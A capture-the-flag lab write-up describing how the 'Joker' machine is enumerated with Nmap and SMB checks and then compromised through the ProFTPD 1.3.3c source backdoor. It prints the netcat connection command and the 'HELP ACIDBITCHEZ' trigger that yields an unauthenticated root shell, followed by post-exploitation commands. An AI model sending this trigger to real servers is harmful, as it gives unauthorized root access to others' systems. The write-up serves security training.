# JOKER – Cybersecurity Lab

##  Overview

Joker is a hands-on Linux penetration testing lab focused on network enumeration, SMB service discovery, FTP service analysis, vulnerability research, and remote code execution through a backdoored version of ProFTPD.

The objective was to identify exposed network services, enumerate SSH and Samba, investigate the non-standard FTP service running on port 2021, identify the ProFTPD 1.3.3c compromised-source backdoor, exploit the vulnerability using a specially crafted FTP command, obtain direct root shell access, and retrieve the final flag.

##  Objectives

- Identify open ports and running services.
- Perform network and service version enumeration using Nmap.
- Identify SSH and Samba services.
- Enumerate SMB shares and guest access.
- Identify the non-standard FTP service running on port 2021.
- Determine the ProFTPD version.
- Research the ProFTPD 1.3.3c compromised-source backdoor.
- Investigate the vulnerability using Exploit-DB.
- Identify the remote code execution vulnerability.
- Establish a connection to the FTP service using Netcat.
- Execute the `HELP ACIDBITCHEZ` backdoor command.
- Obtain a remote root shell.
- Verify root privileges.
- Navigate to the root directory.
- Retrieve the final flag.

##  Lab Information

| Detail | Information |
|---|---|
| Machine Name | Joker |
| Hostname | Joker |
| Target IP | 10.10.10.7 |
| Operating System | Linux (Ubuntu) |
| Kernel Version | 4.15.0-45-generic |
| Domain | N/A |
| Initial Credentials | N/A |
| Initial Access | ProFTPD Backdoor |
| FTP Port | 2021 |
| FTP Service | ProFTPD 1.3.3c |
| SSH Port | 22 |
| SMB Ports | 139, 445 |
| SMB Service | Samba 4.7.6-Ubuntu |
| SMB Guest Access | Enabled |
| Exploitation Method | Compromised Source Backdoor |
| Exploit-DB ID | 15662 |
| CVE (as recorded in report) | CVE-2010-20103 |
| Final Access | Root |
| Final Flag | bb1c2ff8892e4f426c25582ba317b400 |

##  Tools Used

- Nmap – Network and port scanning
- SMB – Samba service enumeration
- Netcat – FTP service connection
- ProFTPD – FTP service analysis
- Exploit-DB – Vulnerability research
- Browser – Exploit documentation analysis
- Linux Commands – System and user enumeration
- uname – Kernel and operating system identification
- whoami – User identity verification
- id – Privilege verification

##  Methodology

### 1. Network Enumeration – Nmap

Started with an Nmap scan against the target to identify open ports and running services.

nmap 10.10.10.7
<img width="1388" height="1044" alt="Screenshot 2026-12-11 175630" src="https://github.com/user-attachments/assets/834bf3db-ce4b-4d22-862d-2bd53ce5d303" />

The scan identified the following open ports:

| Port | Service | Version |
|---|---|---|
| 22/TCP | SSH | OpenSSH |
| 139/TCP | NetBIOS-SSN | Samba |
| 445/TCP | SMB | Samba 4.7.6-Ubuntu |
| 2021/TCP | FTP | ProFTPD 1.3.3c |

Important findings:

- SSH was accessible on port 22.
- Samba was running on ports 139 and 445.
- SMB guest access was enabled.
- FTP was running on the non-standard port 2021.
- The FTP service was identified as ProFTPD 1.3.3c.

The ProFTPD service was selected for further vulnerability investigation.

### 2. SMB Service Enumeration

The Nmap scan identified Samba services on ports 139 and 445.

Service information:

```text
Port 139 – NetBIOS-SSN
Port 445 – Microsoft-DS (SMB)
Samba Version – 4.7.6-Ubuntu
Guest Access – Enabled
Workgroup – WORKGROUP
```

The SMB service was identified as an additional exposed network service.

### 3. FTP Service Identification

Investigated the FTP service running on port 2021.

The service scan identified:

ProFTPD 1.3.3c Server

This version was particularly interesting because ProFTPD 1.3.3c was associated with a compromised-source backdoor.

Further vulnerability research was performed to determine whether the target was affected.

### 4. Vulnerability Research – Exploit-DB

Searched for known vulnerabilities affecting ProFTPD 1.3.3c.

Identified an Exploit-DB entry:

EDB-ID: 15662
Application: ProFTPD 1.3.3c
Vulnerability: Compromised Source Backdoor
Type: Remote Code Execution
Platform: Linux

<img width="2560" height="1416" alt="Screenshot 2026-12-11 181638" src="https://github.com/user-attachments/assets/5fbdc9be-7af2-4ca5-b268-4a0975d5fb07" />

The vulnerability involved a compromised ProFTPD source distribution that contained a backdoor.

The backdoor monitored incoming FTP commands for a specific trigger string.

Reference:

https://www.exploit-db.com/exploits/15662

### 5. ProFTPD Backdoor Analysis

Further investigation of the vulnerability revealed the backdoor trigger command:

HELP ACIDBITCHEZ

<img width="703" height="495" alt="schermata-2010-12-02-a-153817" src="https://github.com/user-attachments/assets/726cc78d-c4fd-468c-8277-8ecd678db977" />


The compromised ProFTPD service was designed to execute the backdoor functionality when it received this specially crafted FTP command.

The documented vulnerability demonstrated that successful exploitation could provide a root-level shell.

### 6. Exploitation – Netcat

Used Netcat to establish a direct connection to the target FTP service.

Executed the following command:

nc -nv 10.10.10.7 2021

<img width="1380" height="396" alt="Screenshot 2026-12-11 181552" src="https://github.com/user-attachments/assets/427895d8-b712-4bd8-9e36-c93df0944e82" />

The connection was successfully established.

The server returned the ProFTPD banner:

220 ProFTPD 1.3.3c Server

This confirmed that the target was running the identified vulnerable service.

### 7. Backdoor Execution

After establishing the FTP connection, sent the identified backdoor trigger command:

HELP ACIDBITCHEZ

Finding:

- The backdoor command was successfully triggered.
- The service provided an interactive shell.
- No valid FTP username or password was required.
- The shell was obtained directly with root privileges.

This confirmed successful remote code execution through the compromised ProFTPD source backdoor.

### 8. Operating System Enumeration

After obtaining the shell, identified the target operating system and kernel information.

Executed:

uname -a

Output identified:

Linux joker 4.15.0-45-generic

The hostname was confirmed as:

Joker

### 9. Root Privilege Verification

Verified the current user:

whoami

Output:

root

Further verified the user and group privileges:

id

Output:

uid=0(root) gid=0(root) groups=0(root),65534(nogroup)

Finding:

- Successfully obtained root-level access.
- No additional privilege escalation was necessary.
- The ProFTPD backdoor directly provided root privileges.

## POST-EXPLOITATION

### 10. Root Directory Enumeration

Navigated to the root user's directory:

cd /root

Listed the available files:

ls

The directory contained several files with random-looking names, along with:

flag.txt

### 11. Final Flag Discovery

Read the final flag:

cat flag.txt

<img width="1126" height="304" alt="Screenshot 2026-12-11 181531" src="https://github.com/user-attachments/assets/162f8b62-b938-490c-a264-9979f28ffb8d" />

**Final Flag:**

```text
bb1c2ff8892e4f426c25582ba317b400
```

The final flag was successfully retrieved.

##  Key Skills Demonstrated

- Network Enumeration
- Nmap Port Scanning
- Service Version Detection
- SSH Service Identification
- SMB Enumeration
- Samba Service Analysis
- Guest Access Identification
- FTP Service Enumeration
- Non-Standard Port Analysis
- ProFTPD Version Identification
- Vulnerability Research
- Exploit-DB
- Compromised Source Code Analysis
- Backdoor Identification
- Netcat
- FTP Protocol Interaction
- Remote Code Execution
- Linux Shell Access
- Linux System Enumeration
- Root Privilege Verification
- Post-Exploitation
- Security Documentation

##  Security Findings

| Finding | Security Impact |
|---|---|
| Exposed SSH service | Provides an externally accessible remote login service. |
| Exposed Samba services | Increases the attack surface of the system. |
| SMB guest access enabled | May allow unauthorized access to SMB resources. |
| Vulnerable ProFTPD 1.3.3c installation | The compromised-source backdoor may allow remote code execution. |
| Backdoor accessible without authentication | Allows an unauthenticated attacker to trigger the backdoor. |
| FTP backdoor provides root access | Results in complete system compromise. |
